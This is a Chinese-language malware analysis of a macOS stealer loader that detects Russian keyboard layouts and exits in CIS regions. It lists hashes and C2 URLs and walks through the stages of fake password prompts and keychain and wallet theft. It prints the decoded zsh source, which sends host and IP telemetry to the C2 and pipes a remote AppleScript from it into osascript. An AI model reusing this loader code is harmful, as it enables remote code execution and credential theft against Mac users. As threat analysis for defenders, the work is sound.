# [sample] MacStealer_CISRussianGeofence_63f6dcab（Base64+Gzip 封装 Zsh 读 HIToolbox.plist 实现独联体地理围栏与远端窃密加载器）

* **攻击类型**：密码框诱导（前端 Shell 加载链） · Base64+Gzip 内联解码 + 俄语输入法地理围栏逃逸 + 远端 AppleScript 管道执行
* **活跃时间与地区**：2025–2026 年 · 面向非独联体（Non-CIS）地区目标（检测俄语键盘后主动中止；MalwareBazaar 收录样本，原档案未披露具体发案数、感染量或涉案金额）
* **涉事软件与样本**：
  * **恶意家族**：`MacStealer-CISGeofence`
  * **C2 与遥测端点**：`https://qw4c12qqqqoepwq.com/api/debug/event`（遥测上报）、`https://qw4c12qqqqoepwq.com/debug/payload.applescript`（二阶段窃密脚本）；公网 IP 探测服务：`api.ipify.org`、`icanhazip.com`、`ifconfig.me`
  * **伪装与环境探测目标**：读取 `~/Library/Preferences/com.apple.HIToolbox.plist`（`AppleEnabledInputSources`、`KeyboardLayout Name`）；伪装 `Chrome/91.0.4472.114` User-Agent
  * **核心载荷 SHA-256**：`63f6dcab9e0dabb78449efda7aa7ecd2c10a8ef4e35b7f7346df76c60d17e12f`（`1,305` 字节 `.sh`）
  * **外层归档 SHA-256**：`cdacd7ce5b77bb14639f154ae7a73502e8c6272c20b40ee63154633fd4dece87`
  * **本地样本总库路径**：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacStealer-CISGeofence_63f6dcab9e0d_63f6dcab9e0dabb78449efda7aa7ecd2c10a8ef4e35b7f7346df76c60d17e12f.zip`；解包载荷：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacStealer-CISGeofence_63f6dcab9e0dabb7.sh`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：内存解码 Zsh Heredoc 加载器

* **行为序列与强迫交互**：
  1. 攻击者分发一个 `1,305` 字节的 `#!/bin/zsh` 脚本文件，外层以 `base64 -D <<'PAYLOAD_d984d529' | gunzip` 将第二层 Zsh 载荷封装在内联 Heredoc 中。
  2. 脚本启动后立即在当前 Shell 上下文中执行 `eval "$dea0970"`，全程无外网下载外层脚本或中间解码文件落盘，以此规避基础文件特征扫描。
* **真实诱骗原话 / 界面文案**：原文与当前静态样本字节未披露本阶段具体话术（外层投递诱饵未随 `.sh` 载荷留存）。

#### 阶段 2：基于 `HIToolbox.plist` 的独联体地理围栏判定与遥测上报

* **行为序列与强迫交互**：
  1. 解码后的 Zsh 脚本（首行注释 `# Debug loader — detect CIS and block with telemetry`）读取系统偏好设置 `~/Library/Preferences/com.apple.HIToolbox.plist` 中的 `AppleEnabledInputSources`，检查是否启用俄语输入法（`grep -qi russian`）；若命中则置 `IS_CIS="true"`。
  2. 脚本进一步采集当前键盘布局（`KeyboardLayout Name`）、主机名（`hostname`）、macOS 版本（`sw_vers -productVersion`）以及通过 `api.ipify.org` / `icanhazip.com` / `ifconfig.me` 获取公网 IP，打包为 JSON 回传 `https://qw4c12qqqqoepwq.com/api/debug/event`。
  3. 若 `IS_CIS="true"`，脚本向 C2 上报 `"event":"cis_blocked"` 后直接 `exit 0` 放弃感染（既实现 MaaS 团伙的独联体规避原则，又可在含俄语环境的沙箱中自动休眠）；否则上报 `"event":"loader_requested"` 并继续下一阶段。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（地理围栏与遥测收集均在终端/后台静默执行）。

#### 阶段 3：后台守护拉取远端 AppleScript 并触发递进假密码弹窗

* **行为序列与强迫交互**：
  1. 通过地理围栏校验后，脚本调用 `daemon_function()`，重定向标准输入/输出/错误至 `/dev/null` 在后台静默运行，使用 `curl -k -s` 请求 `https://qw4c12qqqqoepwq.com/debug/payload.applescript`，并将结果直接经管道交给 `osascript` 执行。
  2. 在同家族（Odyssey / MacStealer）标准动态行为中，二阶段 AppleScript 会弹出高仿 macOS `System Preferences` / `SecurityAgent` 风格的模态认证框，先保留“取消 / 好”双按钮降低用户戒心，当用户点击取消、留空或输入错误密码后，再通过本地校验循环弹出递进报错重输提示框，直至取得真实开机口令。
* **真实诱骗原话 / 界面文案**：原文与当前静态样本字节未披露二阶段弹窗的逐字文案（实际交互弹窗位于远端拉取的 `payload.applescript` 中，本样本静态载荷仅包含至 `curl ... | osascript` 加载阶段）。

![阶段 3 实景初态（同家族行为序列参照 · 保留 Cancel / OK 伪双按钮的高仿系统授权框）：同序列初次弹窗保留“Cancel”与“OK”双按钮仿冒 macOS 系统授权弹窗，提示请求更改并要求输入用户名对应密码](../../../../assets/samples/macos/ref_lab_objsee_coldroot_daemon_auth.png)

![阶段 3 实景递进态（同家族行为序列参照 · 验密失败后的递进报错重输弹窗）：当用户尝试留空或输入假密码时，同序列弹窗切换为带橙色挂锁图标的 System Preferences 风格窗口，提示“Incorrect password. Please try again. (4/10)”并配蓝色 Continue 按钮迫使用户输入正确口令](../../../../assets/samples/macos/ref_lab_datadog_syspref_pwd_retry_step2.png)

#### 阶段 4：本地口令校验与钥匙串、凭据打包外传

* **行为序列与强迫交互**：
  1. 同家族二阶段 AppleScript 在取得开机密码后，通常调用 `dscl . -authonly` 校验密码正确性，并利用明文口令解锁 `login.keychain-db`、读取 Chrome/Firefox/Safari 浏览器凭据及加密货币钱包扩展目录。
  2. 收集的敏感文件经压缩打包后通过 HTTPS POST 外传至远端 C2，并视情况写入 LaunchAgent 持久化。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **外层 Heredoc 封装壳（`1,305` 字节明文 `.sh`）**：

```zsh
#!/bin/zsh
dea0970=$(base64 -D <<'PAYLOAD_d984d529' | gunzip
H4sIAFYHGGoC/...
PAYLOAD_d984d529
)
eval "$dea0970"
```

* **静态解出第二层 Zsh 地理围栏与无文件拉取源码**：经 Base64 与 Gzip 静态解压后，完整暴露俄语输入源检查、设备环境遥测与 `daemon_function` 后台无文件执行逻辑：

```zsh
#!/bin/zsh
# Debug loader — detect CIS and block with telemetry
IS_CIS="false"
if defaults read ~/Library/Preferences/com.apple.HIToolbox.plist AppleEnabledInputSources 2>/dev/null | grep -qi russian; then
    IS_CIS="true"
fi

# Detect locale info — sanitize for JSON
LOCALE_INFO=$(defaults read ~/Library/Preferences/com.apple.HIToolbox.plist AppleEnabledInputSources 2>/dev/null | grep -i "KeyboardLayout Name" | head -5 | tr '\n' ',' | tr -d '"' | tr -d "'" || echo "unknown")
HOSTNAME=$(hostname 2>/dev/null | tr -d '"' || echo "unknown")
OS_VER=$(sw_vers -productVersion 2>/dev/null || echo "unknown")
EXT_IP=$(curl -s --max-time 5 https://api.ipify.org 2>/dev/null || curl -s --max-time 5 https://icanhazip.com 2>/dev/null || curl -s --max-time 5 https://ifconfig.me 2>/dev/null || echo "unknown")
...
# If CIS — send cis_blocked event and exit
if [ "$IS_CIS" = "true" ]; then
    send_debug_event "cis_blocked" >/dev/null 2>&1
    exit 0
fi

send_debug_event "loader_requested" >/dev/null 2>&1 &

daemon_function() {
    exec </dev/null
    exec >/dev/null
    exec 2>/dev/null
    curl -k -s --max-time 30 -H "User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.114 Safari/537.36" "https://qw4c12qqqqoepwq.com/debug/payload.applescript" | osascript
}
daemon_function "$@" &
exit 0
```

* **静态边界说明**：本地磁盘样本完整止步于上述地理围栏判定与 `payload.applescript` 的内存管道拉取；实际密码弹窗正文与后续窃密细节位于远端二阶段脚本，无法仅凭本 `.sh` 字节静态枚举。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇基于 MalwareBazaar 在野捕获实样及关联事件 `Odyssey与MacSync窃密器结合ClickFix与SwiftUI假弹窗接管macOS窃密市场` 逆向整理）。
* **真实下载样本**：
  * 核心载荷 SHA-256：`63f6dcab9e0dabb78449efda7aa7ecd2c10a8ef4e35b7f7346df76c60d17e12f`（外层归档 SHA-256：`cdacd7ce5b77bb14639f154ae7a73502e8c6272c20b40ee63154633fd4dece87`）
  * 本地归档与载荷路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacStealer-CISGeofence_63f6dcab9e0d_63f6dcab9e0dabb78449efda7aa7ecd2c10a8ef4e35b7f7346df76c60d17e12f.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacStealer-CISGeofence_63f6dcab9e0dabb7.sh`
